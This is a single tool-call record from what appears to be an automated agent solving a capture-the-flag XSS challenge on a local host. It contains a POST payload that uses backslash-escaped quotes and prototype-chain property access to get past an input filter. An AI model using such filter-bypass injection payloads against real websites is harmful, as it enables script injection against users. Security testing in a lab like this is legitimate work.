# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试反斜杠转义双引号结合原型链属性访问是否绕过过滤并输出XSS字符串

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证反斜杠转义双引号是否使document.write输出含XSS的HTML标签","directly_call_identifier":"test_backslash_quote_escape_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"Sorry","method":"POST","post-params":"name=\\\"+{}[\\\"filter\\\"]+\\\"","redirect-times":3,"regexp-match":"(?i)(flag|function|XSS)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"测试反斜杠转义双引号结合原型链属性访问是否绕过过滤并输出XSS字符串","identifier":"test_backslash_quote_escape_xss","next_movements":[{"id":"js_expr_with_xss_output","op":"done"}]}
```

